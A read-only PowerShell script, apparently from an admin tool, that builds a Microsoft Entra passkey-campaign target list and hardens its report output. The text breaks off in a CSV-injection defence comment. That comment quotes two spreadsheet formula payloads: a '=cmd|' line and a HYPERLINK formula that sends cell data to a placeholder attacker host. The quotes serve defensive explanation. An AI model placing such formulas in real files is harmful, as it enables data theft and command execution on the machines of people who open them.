#Requires -Version 7.4
<#
.SYNOPSIS
    Read-only: lists the active users of one tenant for a passkey registration campaign,
    and every account left out with the reason it was left out.

.DESCRIPTION
    Answers "who should the passkey registration campaign target?" for one Microsoft
    Entra tenant. An active user here is an account that is all of:

      - a member, not a guest (userType Member)
      - not an external user: no externalUserState and no federated identity. A B2B member
        is external; passkey registration is not supported for external users in the
        resource tenant (Learn: passkeys (FIDO2), Known issues)
      - enabled
      - licensed (at least one assigned license, direct or group-based)
      - signed in successfully within -ActiveWithinDays (lastSuccessfulSignInDateTime)
      - not a break-glass account named in -BreakGlassUpn
      - not named in -ExcludeUpn and not matched by -ExcludeUpnPattern

    Everyone else goes to a second file with every reason that applied, so the audience
    reconciles: directory total = audience + excluded.

    Shared mailboxes, rooms and equipment are normally disabled and unlicensed, so the
    rules above drop them. One that is enabled, licensed and signing in looks exactly like
    a person to Graph: name it in -ExcludeUpn. Service accounts have no Graph marker at all,
    so they are excluded by name or pattern, and the InteractiveSignInInWindow column flags
    accounts with no interactive sign-in attempt in the window for review: the campaign
    nudge only appears during an interactive MFA sign-in.

    Every Graph call is an HTTP GET. Nothing in the tenant changes. The audience file is
    the input to Set-EntraPasskeyCampaign.ps1, which is the only script in this repository
    that writes, and only when told to.

    Needs Microsoft Entra ID P1 or P2 for sign-in activity. Without it there is no way to
    tell an active account from an idle one, so the run stops rather than guessing.

.PARAMETER TenantId
    Tenant GUID or verified domain. Always pass it when you work across tenants: a Graph
    session is reused only when its tenant GUID equals this value.

.PARAMETER ActiveWithinDays
    How recent a successful sign-in must be. Default 30.

.PARAMETER BreakGlassUpn
    Emergency-access accounts. Each must exist, or the run stops: a typo here would
    otherwise put a break-glass account into the campaign without a word.

.PARAMETER ExcludeUpn
    Exact UPNs to leave out (shared mailboxes that sign in, named service accounts).

.PARAMETER ExcludeUpnPattern
    Regular expressions matched against the UPN, for naming conventions such as '^svc-'.

.PARAMETER OutputPath
    Path of the audience CSV. Defaults to reports\<label>\<label>_<date>_CampaignAudience.csv
    beside this script, where <label> is -CustomerName or the signed-in account's domain.

.PARAMETER Now
    The clock the sign-in window is measured from. For tests; leave it out.

.EXAMPLE
    ./Get-EntraPasskeyCampaignAudience.ps1 -TenantId contoso-example.com `
        -BreakGlassUpn bg01@contoso-example.com, bg02@contoso-example.com `
        -ExcludeUpnPattern '^svc-', '^scan@'

.NOTES
    Delegated scopes: User.Read.All, AuditLog.Read.All. Recommended role: Global Reader.
    See docs/Passkey-Campaign.md for the whole campaign runbook.
#>
[CmdletBinding()]
param(
    [Parameter()]
    [string]$TenantId,

    [Parameter()]
    [ValidateRange(1, 180)]
    [int]$ActiveWithinDays = 30,

    [Parameter()]
    [string[]]$BreakGlassUpn = @(),

    [Parameter()]
    [string[]]$ExcludeUpn = @(),

    # Validated at binding, like the assessment's: a pattern that does not compile should
    # stop the run before any tenant is contacted.
    [Parameter()]
    [ValidateScript({
            foreach ($pattern in $_) {
                if ([string]::IsNullOrWhiteSpace($pattern)) {
                    throw 'An -ExcludeUpnPattern entry is empty. An empty pattern matches every user.'
                }
                try { [void][regex]::new($pattern) }
                catch { throw "-ExcludeUpnPattern entry '$pattern' is not a valid regular expression: $($_.Exception.Message)" }
            }
            $true
        })]
    [string[]]$ExcludeUpnPattern = @(),

    [Parameter()]
    [string]$CustomerName,

    [Parameter()]
    [string]$OutputPath,

    [Parameter()]
    [switch]$SkipAclHardening,

    [Parameter()]
    [datetime]$Now
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

$script:GraphBase = 'https://graph.microsoft.com/v1.0'

# Never blank, for the same reason as the assessment's markers: an empty cell reads as "no".
$script:NoReportRowMarker = '(no row in registration report)'
$script:NotReadMarker = '(not read)'

# The assessment's own classification, copied. tests/CampaignAudience.Tests.ps1 fails the
# build if either list drifts from Get-EntraSmsVoiceMigrationImpact.ps1, so a passkey that
# one script counts cannot be missing from the other.
$phoneMethods = @(
    'mobilePhone', 'alternateMobilePhone', 'officePhone', 'smsSignIn'
    'sms', 'mobileSMS', 'mobileCall', 'alternateMobileCall'
)
$passkeyMethods = @(
    'passKeyDeviceBound'
    'passKeyDeviceBoundAuthenticator'
    'passKeyDeviceBoundWindowsHello'
    'passKeySynced'
    'fido2SecurityKey'
    'fido'
)

$script:AudienceColumns = @(
    'UserId', 'UserPrincipalName', 'DisplayName', 'LastSuccessfulSignInUtc', 'LastInteractiveSignInUtc',
    'InteractiveSignInInWindow', 'IsAdmin', 'PasskeyMethods', 'PhoneMethods', 'OnPremisesSynced'
)
$script:ExcludedColumns = @($script:AudienceColumns + 'ExclusionReasons')

function ConvertTo-UtcTimestamp {
    # Graph hands back ISO 8601 text, and ConvertFrom-Json in PowerShell 7 turns it into a
    # DateTime whose Kind depends on the string. Both forms are normalized to UTC here so a
    # sign-in is never shifted by the operator's time zone across the window's edge.
    param([AllowNull()]$Value)

    if ($null -eq $Value -or [string]::IsNullOrWhiteSpace([string]$Value)) { return $null }
    if ($Value -is [datetime]) {
        if ($Value.Kind -eq [System.DateTimeKind]::Unspecified) { return [datetime]::SpecifyKind($Value, [System.DateTimeKind]::Utc) }
        return $Value.ToUniversalTime()
    }
    $parsed = [System.DateTimeOffset]::MinValue
    if ([System.DateTimeOffset]::TryParse([string]$Value, [System.Globalization.CultureInfo]::InvariantCulture,
            [System.Globalization.DateTimeStyles]::AssumeUniversal, [ref]$parsed)) {
        return $parsed.UtcDateTime
    }
    return $null
}

# A verbatim copy of the assessment's, held equal by a test, so the audience and the
# assessment's campaign exports hold back the same people. Its last comment speaks of the
# assessment's dates; here the same direction keeps an unread user in the audience.
function Test-ExternalUser {
    # Whether a user authenticates with credentials homed outside this tenant, which is what
    # Microsoft means by an external user when it gives them until 2027-07-01. Not userType:
    # Microsoft states the two are independent -- a B2B member is external, an internal
    # guest is not, and internal guests stay on 2027-02-01
    # (https://learn.microsoft.com/entra/identity/authentication/concept-sms-voice-retirement-faq).
    #
    # Two signals, from "Understand and manage the properties of B2B guest users"
    # (https://learn.microsoft.com/entra/external-id/user-properties) and the objectIdentity
    # resource (https://learn.microsoft.com/graph/api/resources/objectidentity):
    #
    #   * An identity whose signInType is 'federated': credentials issued by somebody else
    #     (ExternalAzureAD, a Microsoft account, google.com, mail one-time passcode, a SAML
    #     issuer). A local account's identities carry the tenant's own domain under
    #     'userPrincipalName', 'emailAddress' or 'userName' instead. The signInType is used
    #     rather than the issuer string because Learn names the issuer two ways for an
    #     Entra guest (ExternalAzureAD, or the guest's own domain), and either way the
    #     identity is federated.
    #   * externalUserState set at all. Before an invitation is redeemed the identities
    #     still show the host's domain, so without this a pending B2B invitee would read as
    #     internal. Learn: 'PendingAcceptance' or 'Accepted' for invited users, null for
    #     everyone else.
    #
    # Everything else is internal -- including a user whose identities did not come back.
    # That is the conservative direction: it gives the earlier date, so an unread property
    # can make a deadline look closer than it is, never further away.
    param([Parameter(Mandatory)][AllowNull()]$User)

    if ($null -eq $User) { return $false }
    if (-not [string]::IsNullOrWhiteSpace([string](Get-PropertyValue $User 'externalUserState'))) { return $true }
    foreach ($identity in @(Get-PropertyValue $User 'identities')) {
        if ($null -eq $identity) { continue }
        if ([string](Get-PropertyValue $identity 'signInType') -eq 'federated') { return $true }
    }
    return $false
}

function Get-CampaignAudienceDecision {
    <#
    .SYNOPSIS
        Decides whether one user object belongs in the campaign audience, and why not.
    .DESCRIPTION
        Every rule is evaluated and every reason that applies is returned, rather than the
        first one: "Disabled; Unlicensed" tells a technician this is a leaver, where
        "Disabled" alone leaves them guessing whether to re-enable it.
    #>
    param(
        [Parameter(Mandatory)][object]$User,
        [Parameter(Mandatory)][datetime]$CutoffUtc,
        [Parameter(Mandatory)][AllowEmptyCollection()][System.Collections.Generic.HashSet[string]]$BreakGlassIds,
        [AllowEmptyCollection()][string[]]$ExcludeUpn = @(),
        [AllowEmptyCollection()][string[]]$ExcludeUpnPattern = @()
    )

    $reasons = [System.Collections.Generic.List[string]]::new()
    $id = [string](Get-PropertyValue $User 'id')
    $upn = [string](Get-PropertyValue $User 'userPrincipalName')

    if ($id -and $BreakGlassIds.Contains($id)) { $reasons.Add('BreakGlass') }

    # Compared as text: a missing userType is not "Member", and anything that is not
    # positively a member stays out of a bulk campaign.
    $userType = [string](Get-PropertyValue $User 'userType')
    if ($userType -ne 'Member') { $reasons.Add($(if ($userType) { "NotMember ($userType)" } else { 'NotMember (userType not returned)' })) }

    # External users -- a B2B member as much as a guest -- cannot register a passkey here:
    # passkey registration "isn't supported for external users in the resource tenant"
    # (https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues).
    # A campaign would nudge them to do what they cannot. Missing identity data reads as
    # internal and the user stays in, the direction this script already takes with an
    # unknown: a nudge an external user cannot complete costs nothing, an internal user
    # silently dropped from the campaign costs their registration.
    if (Test-ExternalUser -User $User) { $reasons.Add('External (cannot register a passkey in this tenant)') }

    if ((Get-PropertyValue $User 'accountEnabled') -ne $true) { $reasons.Add('Disabled') }

    # -contains is case-insensitive, which is what a UPN comparison wants.
    if ($upn -and $ExcludeUpn -contains $upn) { $reasons.Add('ExcludedByName') }
    foreach ($pattern in $ExcludeUpnPattern) {
        if ($upn -match $pattern) { $reasons.Add("ExcludedByPattern ($pattern)"); break }
    }

    if (@(Get-PropertyValue $User 'assignedLicenses').Where({ $null -ne $_ }).Count -eq 0) { $reasons.Add('Unlicensed') }

    $activity = Get-PropertyValue $User 'signInActivity'
    $lastSuccess = ConvertTo-UtcTimestamp (Get-PropertyValue $activity 'lastSuccessfulSignInDateTime')
    $lastInteractive = ConvertTo-UtcTimestamp (Get-PropertyValue $activity 'lastSignInDateTime')

    # Successful sign-ins only. lastSignInDateTime records attempts, failures included, so a
    # leaver whose old phone keeps retrying would look active by it.
    if ($null -eq $lastSuccess) { $reasons.Add('NoSuccessfulSignInRecorded') }
    elseif ($lastSuccess -lt $CutoffUtc) { $reasons.Add('NoSuccessfulSignInInWindow') }

    [PSCustomObject]@{
        Included                  = ($reasons.Count -eq 0)
        Reasons                   = ($reasons -join '; ')
        LastSuccessfulSignInUtc   = $lastSuccess
        LastInteractiveSignInUtc  = $lastInteractive
        # Interactive attempts only. An account that only ever signs in silently (a sync or
        # app account, a mailbox read by a service) will never see the nudge, so it is
        # flagged for a human to look at rather than silently dropped.
        InteractiveSignInInWindow = ($null -ne $lastInteractive -and $lastInteractive -ge $CutoffUtc)
    }
}

function Get-MethodMatch {
    # The registered methods that fall in one classification list, joined for a CSV cell.
    # Blank means none, following the assessment's PasskeyMethods convention.
    param(
        [AllowNull()][object[]]$Registered,
        [Parameter(Mandatory)][string[]]$List
    )
    return (@($Registered | Where-Object { $_ -and $_ -in $List }) -join ', ')
}

function New-AudienceRow {
    param(
        [Parameter(Mandatory)][object]$User,
        [Parameter(Mandatory)][object]$Decision,
        [AllowNull()][object]$Registration,
        [switch]$RegistrationUnread
    )

    $format = { param($value) if ($null -eq $value) { '' } else { $value.ToString('yyyy-MM-ddTHH:mm:ssZ', [System.Globalization.CultureInfo]::InvariantCulture) } }

    if ($RegistrationUnread) {
        $isAdmin = $script:NotReadMarker; $passkeys = $script:NotReadMarker; $phones = $script:NotReadMarker
    }
    elseif ($null -eq $Registration) {
        $isAdmin = $script:NoReportRowMarker; $passkeys = $script:NoReportRowMarker; $phones = $script:NoReportRowMarker
    }
    else {
        $methods = @(Get-PropertyValue $Registration 'methodsRegistered')
        $isAdmin = [string](Get-PropertyValue $Registration 'isAdmin')
        $passkeys = Get-MethodMatch -Registered $methods -List $passkeyMethods
        $phones = Get-MethodMatch -Registered $methods -List $phoneMethods
    }

    [PSCustomObject][ordered]@{
        UserId                    = [string](Get-PropertyValue $User 'id')
        UserPrincipalName         = [string](Get-PropertyValue $User 'userPrincipalName')
        DisplayName               = [string](Get-PropertyValue $User 'displayName')
        LastSuccessfulSignInUtc   = & $format $Decision.LastSuccessfulSignInUtc
        LastInteractiveSignInUtc  = & $format $Decision.LastInteractiveSignInUtc
        InteractiveSignInInWindow = $(if ($Decision.InteractiveSignInInWindow) { 'Yes' } else { 'No' })
        IsAdmin                   = $isAdmin
        PasskeyMethods            = $passkeys
        PhoneMethods              = $phones
        OnPremisesSynced          = $(if ((Get-PropertyValue $User 'onPremisesSyncEnabled') -eq $true) { 'Yes' } else { 'No' })
        ExclusionReasons          = $Decision.Reasons
    }
}

function Connect-AudienceGraph {
    # Read-only scopes. The audience is a read; the write scopes belong to
    # Set-EntraPasskeyCampaign.ps1 -Apply alone.
    param([string]$TenantId)

    $requiredScopes = @('User.Read.All', 'AuditLog.Read.All')
    $context = Get-MgContext -ErrorAction SilentlyContinue
    $currentScopes = if ($context) { @(Get-PropertyValue $context 'Scopes') } else { @() }
    $hasScopes = $context -and (@($requiredScopes | Where-Object { $_ -notin $currentScopes }).Count -eq 0)
    # Matched on the tenant GUID only, as in the assessment: a domain cannot be compared with
    # the context, and accepting a session by the account's domain once read a guest session
    # in another customer's tenant.
    $correctTenant = (-not $TenantId) -or ($context -and ($context.TenantId -eq $TenantId))

    if (-not ($hasScopes -and $correctTenant)) {
        $connect = @{ Scopes = $requiredScopes; NoWelcome = $true }
        if ($TenantId) { $connect.TenantId = $TenantId }
        Connect-MgGraph @connect | Out-Null
    }

    $final = Get-MgContext
    if (-not $final) { throw 'Microsoft Graph connection was not established.' }
    if ($TenantId -match '^[0-9a-fA-F]{8}-([0-9a-fA-F]{4}-){3}[0-9a-fA-F]{12}$' -and $final.TenantId -ne $TenantId) {
        throw "Connected tenant $($final.TenantId) does not match requested tenant $TenantId. Aborting to avoid a mislabeled audience."
    }
    Write-Host "Connected tenant: $($final.TenantId) as $(ConvertTo-ConsoleSafeText ([string](Get-PropertyValue $final 'Account')))" -ForegroundColor Cyan
    return $final
}

# ---------------------------------------------------------------------------
# Shared helpers, copied verbatim from Get-EntraSmsVoiceMigrationImpact.ps1.
# tests/OutputHardening.Tests.ps1 and tests/CampaignAudience.Tests.ps1 keep them identical.
# ---------------------------------------------------------------------------

function ConvertTo-ConsoleSafeText {
    # Policy, strength and group names are typed by whoever administers the customer tenant,
    # and the console is where a technician reads the verdict. An ESC in a name is a terminal
    # escape sequence (recolor, rewrite the line above, retitle the window); a newline or
    # U+2028 forges a fake line such as a green "NO enabled policy" being absent; bidi
    # overrides reorder what is shown. Each becomes U+FFFD so the tampering stays visible
    # instead of silently vanishing. Display only: the CSVs keep the raw value.
    param([AllowNull()][AllowEmptyString()][string]$Text)
    if ([string]::IsNullOrEmpty($Text)) { return $Text }
    return [regex]::Replace($Text, '[\p{Cc}\u2028\u2029\u200E\u200F\u202A-\u202E\u2066-\u2069]', [string][char]0xFFFD)
}

function Get-PropertyValue {
    # StrictMode Latest throws on missing properties. Graph omits properties rather than
    # returning nulls, so every read of a Graph payload goes through this accessor.
    param($Object, [Parameter(Mandatory)][string]$Name)

    if ($null -eq $Object) { return $null }
    $property = $Object.PSObject.Properties[$Name]
    if ($property) { return $property.Value }
    return $null
}

function Get-SafeFileLabel {
    # Anything operator-supplied or tenant-derived is untrusted before it reaches a path:
    # strip path characters and traversal, collapse whitespace, refuse to return a
    # component that could climb out of the folder it names.
    param([string]$Value)

    if ([string]::IsNullOrWhiteSpace($Value)) { return '' }
    $safe = ($Value -replace '[\\/:*?"<>|]', '_') -replace '\s+', '-'
    return [System.IO.Path]::GetFileName($safe.Trim().Trim('.'))
}

function Get-DefaultOutputPath {
    # reports\<tenant>\<tenant>_<date>.csv -- a folder per tenant, files named from the
    # tenant rather than a timestamp, because "which of these five numbered files is the
    # one I attach to this client's ticket" is a question nobody should be answering.
    #
    # The label is the best human name available: -CustomerName when given, otherwise the
    # domain of the signed-in account, otherwise a domain passed as -TenantId, and only
    # then the tenant GUID. Date, not time: a re-run the same day replaces that day's
    # files, which is what a correction run is for; different days sit side by side.
    #
    # Everything lands under reports\ because .gitignore excludes that folder wholesale --
    # live tenant evidence must never be committable no matter what the tenant is called.
    param(
        [string]$CustomerName,
        [string]$Account,
        [string]$TenantId,
        [Parameter(Mandatory)][string]$TenantGuid,
        [Parameter(Mandatory)][string]$BaseDirectory,
        [Parameter(Mandatory)][datetime]$RunDate,
        # A Tenant Profile name. When set it names the folder and files instead of the
        # customer: several tenants of one customer share a CustomerName, and would
        # otherwise overwrite each other's same-day files (docs/adr/0002-profile-sweep-folders-by-profile-name.md).
        [string]$TenantProfileName
    )

    $label = Get-SafeFileLabel $TenantProfileName
    if (-not $label) { $label = Get-SafeFileLabel $CustomerName }
    if (-not $label -and $Account -match '@') {
        $label = Get-SafeFileLabel (($Account -split '@')[-1])
    }
    if (-not $label -and $TenantId -and
        $TenantId -notmatch '^[0-9a-fA-F]{8}-([0-9a-fA-F]{4}-){3}[0-9a-fA-F]{12}$' -and
        $TenantId -notin @('common', 'organizations', 'consumers')) {
        $label = Get-SafeFileLabel $TenantId
    }
    if (-not $label) { $label = $TenantGuid }

    # Dated by the operator's own calendar day, not the UTC one. A run at 18:30 in Chicago
    # is a 00:30 UTC run the next day; naming it for tomorrow put an evening correction run
    # beside the morning's file instead of replacing it, and dated a ticket attachment a
    # day the operator had not reached yet. A UTC instant is converted here so callers can
    # keep passing the run's UTC start time; anything else is taken as already local.
    $day = if ($RunDate.Kind -eq [System.DateTimeKind]::Utc) { $RunDate.ToLocalTime() } else { $RunDate }

    $folder = Join-Path -Path $BaseDirectory -ChildPath (Join-Path 'reports' $label)
    return Join-Path -Path $folder -ChildPath ('{0}_{1:yyyy-MM-dd}.csv' -f $label, $day)
}

function Invoke-GraphGet {
    # Single GET with bounded exponential backoff. Graph throttles report and directory
    # endpoints aggressively at multi-thousand-user scale; an unhandled 429 halfway through
    # pagination produces a silently incomplete assessment, which is worse than a slow one.
    param(
        [Parameter(Mandatory)][string]$Uri,
        [ValidateRange(1, 10)][int]$MaxAttempts = 5
    )

    $attempt = 0
    while ($true) {
        $attempt++
        try {
            return Invoke-MgGraphRequest -Method GET -Uri $Uri -OutputType PSObject -ErrorAction Stop
        }
        catch {
            $status = $null
            $responseProperty = $_.Exception.PSObject.Properties['Response']
            if ($responseProperty -and $responseProperty.Value) {
                $status = [int]$responseProperty.Value.StatusCode
            }

            # Only transient server-side conditions are retried. 401/403/404 fail fast.
            if ($attempt -ge $MaxAttempts -or $status -notin @(429, 503, 504)) { throw }

            $delaySeconds = [math]::Min(60, [math]::Pow(2, $attempt))
            Write-Verbose "Graph returned HTTP $status for $Uri. Retry $attempt of $MaxAttempts in $delaySeconds second(s)."
            Start-Sleep -Seconds $delaySeconds
        }
    }
}

function Get-GraphCollection {
    # Follows @odata.nextLink to completion. Partial pagination is treated as a hard failure
    # by Invoke-GraphGet rather than being swallowed into a short result set.
    param(
        [Parameter(Mandatory)][string]$Uri,
        # 20,000 pages at the $top=999 this script asks for is roughly twenty million
        # objects -- far past any tenant, and far short of running all night.
        [ValidateRange(1, 1000000)][int]$MaxPages = 20000
    )

    # The loop condition is a value the server controls, so it gets a bound and a cycle
    # check. A nextLink pointing back at the page that produced it -- a $skiptoken the
    # endpoint did not honour, or a gateway that rewrote the URL -- otherwise spins here
    # forever, adding a page of duplicates to $items on every pass until the process runs
    # out of memory. During an unattended ninety-tenant sweep that is not a slow run; it is
    # a sweep that never finishes and never says why.
    #
    # Both guards throw rather than returning what was collected so far: a short result set
    # that looks complete is exactly the silent undercount this function exists to avoid.
    $items = [System.Collections.Generic.List[object]]::new()
    $seen = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $next = $Uri
    $page = 0

    # Where every following page must come from: the same HTTPS host and port as the first
    # request, which this script builds from $script:GraphBase. A next-page link is a value
    # the server supplies and is followed verbatim, so it is checked rather than trusted.
    #
    # Not a credential question. Microsoft.Graph.Authentication 2.41.2 was observed to
    # attach the token only to the Graph hosts it knows, to refuse plain HTTP to them, and
    # to drop the token when a Graph response redirects elsewhere. It does still SEND the
    # request to any other host, though, and whatever comes back would be read here as this
    # tenant's data -- an empty role list from the wrong server would make everyone look
    # unprivileged. Matching the first request's origin rather than a hard-coded host keeps
    # this correct for whichever Graph endpoint the base URI names.
    $origin = $null
    [void][System.Uri]::TryCreate($Uri, [System.UriKind]::Absolute, [ref]$origin)

    while ($next) {
        if (-not $seen.Add([string]$next)) {
            throw "Graph pagination looped: $next was returned as the next page of itself. Aborting rather than reporting a partial result as complete."
        }

        $page++
        if ($page -gt $MaxPages) {
            throw "Graph pagination exceeded $MaxPages pages for $Uri. Aborting rather than reporting a partial result as complete."
        }

        $response = Invoke-GraphGet -Uri $next
        if ($response.PSObject.Properties.Name -contains 'value') {
            foreach ($item in @($response.value)) { $items.Add($item) }
            $next = Get-PropertyValue $response '@odata.nextLink'

            if ($next) {
                $candidate = $null
                $sameOrigin = $origin -and $origin.Scheme -eq 'https' -and
                    [System.Uri]::TryCreate([string]$next, [System.UriKind]::Absolute, [ref]$candidate) -and
                    $candidate.Scheme -eq 'https' -and
                    [string]::IsNullOrEmpty($candidate.UserInfo) -and
                    [string]::Equals($candidate.Host, $origin.Host, [System.StringComparison]::OrdinalIgnoreCase) -and
                    $candidate.Port -eq $origin.Port
                if (-not $sameOrigin) {
                    throw "Graph returned a next page at an unexpected destination ($next) for $Uri. Only HTTPS on the same host as the first request is followed; aborting rather than reading another server's reply as this tenant's data."
                }
            }
        }
        else {
            $items.Add($response)
            $next = $null
        }
    }
    return $items.ToArray()
}

function New-ProtectedDirectory {
    # Creates a report folder, and each missing parent, owner-only. The files inside are
    # already private, but a folder New-Item creates takes the umask (0755 on most Linux
    # hosts) or the parent's inherited ACL, so any local account could list it -- and the
    # file names carry the customer label and say which file is the targeting list.
    #
    # Only levels this call creates are restricted. A folder that already exists was chosen
    # by the operator (C:\Reports, a home directory) and changing its permissions would be
    # a surprise this tool has no business springing. -SkipAclHardening, as everywhere,
    # leaves permissions as the location gives them.
    #
    # Under a shared parent (/tmp, a team share) another account can win the race and create
    # a level first, or plant a link where the folder should be. CreateDirectory succeeds
    # quietly on an existing folder, so without the checks below the reports would land in a
    # folder somebody else owns and can read. A level this call meant to create that already
    # exists, a link, or a folder owned by another account (Administrators is accepted on
    # Windows, where it owns folders an elevated operator creates) stops the run instead.
    param(
        [Parameter(Mandatory)][string]$Path,
        [switch]$SkipAclHardening
    )

    $assertOwned = {
        param([string]$Folder)
        $item = Get-Item -LiteralPath $Folder -Force -ErrorAction Stop
        if ($item.LinkType -or ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)) {
            throw "Refusing to write reports into $Folder`: it is a link, so its contents would land wherever it points."
        }
        if ($IsWindows) {
            $owner = (Get-Acl -LiteralPath $Folder).GetOwner([System.Security.Principal.SecurityIdentifier]).Value
            $owned = $owner -in @([System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value, 'S-1-5-32-544')
        }
        else {
            $owned = [string]$item.User -eq [System.Environment]::UserName
        }
        if (-not $owned) {
            throw "Refusing to write reports into $Folder`: it is owned by another account, which could read them. Choose a folder this account owns."
        }
    }

    $full = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Path)
    $missing = [System.Collections.Generic.List[string]]::new()
    $cursor = $full
    while ($cursor -and -not (Test-Path -LiteralPath $cursor)) {
        $missing.Insert(0, $cursor)
        $cursor = Split-Path -Parent $cursor
    }
    if ($missing.Count -eq 0 -and -not $SkipAclHardening) { & $assertOwned $full }

    foreach ($level in $missing) {
        if (-not $SkipAclHardening -and (Test-Path -LiteralPath $level)) {
            throw "Refusing to write reports into $level`: it appeared while this run was creating it, so another account may control it."
        }
        if (-not $IsWindows -and -not $SkipAclHardening) {
            # 0700 at creation, so there is no moment the folder is listable. The umask can
            # only narrow it further.
            [void][System.IO.Directory]::CreateDirectory($level, [System.IO.UnixFileMode]448)
        }
        else {
            New-Item -ItemType Directory -Path $level -Force | Out-Null
        }
        if (-not $SkipAclHardening) {
            & $assertOwned $level
            Protect-OutputFile -Path $level -Directory
        }
    }
}

function Write-ProtectedFile {
    # Every report file is written through here, so none is ever readable by another local
    # account, and none is ever visible under its real name half-written.
    #
    # Two failures this closes. A file created by Export-Csv or Set-Content takes the umask
    # (0644 on most Linux hosts, inherited ACLs on a Windows share), and used to be narrowed
    # only after every row was already in it -- anyone who opened it in that window kept the
    # handle and could read the lot. And a run stopped mid-write left a truncated CSV under
    # the final name, which looks exactly like a complete one.
    #
    # So: create an empty temporary file beside the target, private from the moment it
    # exists (0600 or an owner-only ACL at creation, then Protect-OutputFile), write into
    # it, and rename it over the target only once the write has finished. A rename within
    # one folder replaces the old file in one step and keeps the new file's permissions.
    param(
        [Parameter(Mandatory)][string]$TargetPath,
        # Receives the temporary path and writes the content to it. Must not refer to
        # $TargetPath: the caller's own variables are visible to it, this one is not its own.
        [Parameter(Mandatory)][scriptblock]$Writer,
        [switch]$SkipAclHardening
    )

    # Resolved to a full path first: the .NET calls below resolve a relative path against the
    # process directory, which is not PowerShell's current location.
    $target = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($TargetPath)
    if (Test-Path -LiteralPath $target -PathType Container) {
        throw "Cannot write $target`: a folder already has that name."
    }
    $directory = Split-Path -Parent $target
    New-ProtectedDirectory -Path $directory -SkipAclHardening:$SkipAclHardening
    $temp = Join-Path $directory ('.{0}.{1}.partial' -f [System.IO.Path]::GetFileName($target), [guid]::NewGuid().ToString('n'))

    $currentSid = if ($IsWindows) { [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value }
    $allowedSids = @($currentSid, 'S-1-5-32-544')

    # Created already private rather than narrowed afterwards. On Linux and macOS that is
    # mode 0600 at creation (.NET 7, so PowerShell 7.3+; resolved by name so this still
    # parses on an older PowerShell). On Windows the file is created with an owner-only,
    # non-inheriting ACL: created plainly it would inherit the folder's ACL for the moment
    # before Protect-OutputFile ran, and anyone allowed by it could open a handle then and
    # keep it while the report was written.
    $optionsType = 'System.IO.FileStreamOptions' -as [type]
    $modeType = 'System.IO.UnixFileMode' -as [type]
    if (-not $IsWindows -and -not $SkipAclHardening -and $optionsType -and $modeType -and $optionsType.GetProperty('UnixCreateMode')) {
        $options = $optionsType::new()
        $options.Mode = [System.IO.FileMode]::CreateNew
        $options.Access = [System.IO.FileAccess]::Write
        $options.UnixCreateMode = [Enum]::ToObject($modeType, 384)
        [System.IO.FileStream]::new($temp, $options).Dispose()
    }
    elseif ($IsWindows -and -not $SkipAclHardening) {
        $security = [System.Security.AccessControl.FileSecurity]::new()
        $security.SetAccessRuleProtection($true, $false)
        foreach ($sid in $allowedSids) {
            $security.AddAccessRule([System.Security.AccessControl.FileSystemAccessRule]::new(
                    [System.Security.Principal.SecurityIdentifier]::new($sid),
                    [System.Security.AccessControl.FileSystemRights]::FullControl,
                    [System.Security.AccessControl.AccessControlType]::Allow))
        }
        [System.IO.FileSystemAclExtensions]::Create(
            [System.IO.FileInfo]::new($temp), [System.IO.FileMode]::CreateNew,
            [System.Security.AccessControl.FileSystemRights]::Write, [System.IO.FileShare]::None,
            4096, [System.IO.FileOptions]::None, $security).Dispose()
    }
    else {
        [System.IO.File]::Open($temp, [System.IO.FileMode]::CreateNew, [System.IO.FileAccess]::Write).Dispose()
    }

    # Checked before the write and again before the rename. The second check is for the
    # Writer's window: another process with rights in the folder could swap the temporary
    # file for a link or a file of its own, and the rename would then publish whatever that
    # is under the report's name. So it must still be a plain file, owned by this account,
    # and private.
    $assertPrivate = {
        param([string]$File)
        $private = $false
        try {
            $item = Get-Item -LiteralPath $File -Force -ErrorAction Stop
            $plain = -not $item.PSIsContainer -and -not $item.LinkType -and
                -not ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)
            if ($plain -and $IsWindows) {
                $acl = Get-Acl -LiteralPath $File
                $rules = @($acl.GetAccessRules($true, $true, [System.Security.Principal.SecurityIdentifier]))
                $private = $acl.GetOwner([System.Security.Principal.SecurityIdentifier]).Value -in $allowedSids -and
                    $acl.AreAccessRulesProtected -and $rules.Count -gt 0 -and
                    @($rules | Where-Object { $_.IdentityReference.Value -notin $allowedSids }).Count -eq 0
            }
            elseif ($plain -and $modeType) {
                $private = [string]$item.User -eq [System.Environment]::UserName -and
                    [int]([System.IO.FileInfo]::new($File).UnixFileMode) -eq 384
            }
        }
        catch { $private = $false }
        if (-not $private) {
            throw "Could not keep $TargetPath restricted to this account, so nothing was written to it. Write to a filesystem that supports permissions in a folder no other account can write to, run on PowerShell 7.3 or later on Linux and macOS, or pass -SkipAclHardening to accept the default permissions knowingly."
        }
    }

    try {
        # Narrowed while still empty, and checked: nothing is written until the file is
        # verifiably private. Protect-OutputFile only warns when a filesystem refuses a
        # permission change, which is right for a finished file but not here, where it would
        # mean writing the report into a file anyone can read. Writing into an existing file
        # keeps its permissions, and so does the rename below.
        if (-not $SkipAclHardening) {
            Protect-OutputFile -Path $temp
            & $assertPrivate $temp
        }
        & $Writer $temp
        if (-not $SkipAclHardening) { & $assertPrivate $temp }
        # File.Move rather than Move-Item: Move-Item puts the file INSIDE a folder of that
        # name instead of failing, and overwrite:$true is a single rename on the same volume.
        [System.IO.File]::Move($temp, $target, $true)
    }
    catch {
        Remove-Item -LiteralPath $temp -Force -ErrorAction SilentlyContinue
        throw
    }
}

function Protect-CsvInjection {
    # CSV/formula injection. A display name of "=cmd|'/c calc'!A1" or
    # "=HYPERLINK(""http://attacker/""&A1,""Click"")" executes when the report is opened in
    # Excel, exfiltrating the row it sits next to. Display names are attacker-influenceable
    # in tenants that allow self-service profile edits or B2B invites, and this report is
    # specifically a file that a manager will open in Excel. Prefixing the value with a
    # single quote makes Excel treat it as literal text.
    #
    # The trigger is looked for past any leading whitespace or control characters, and in
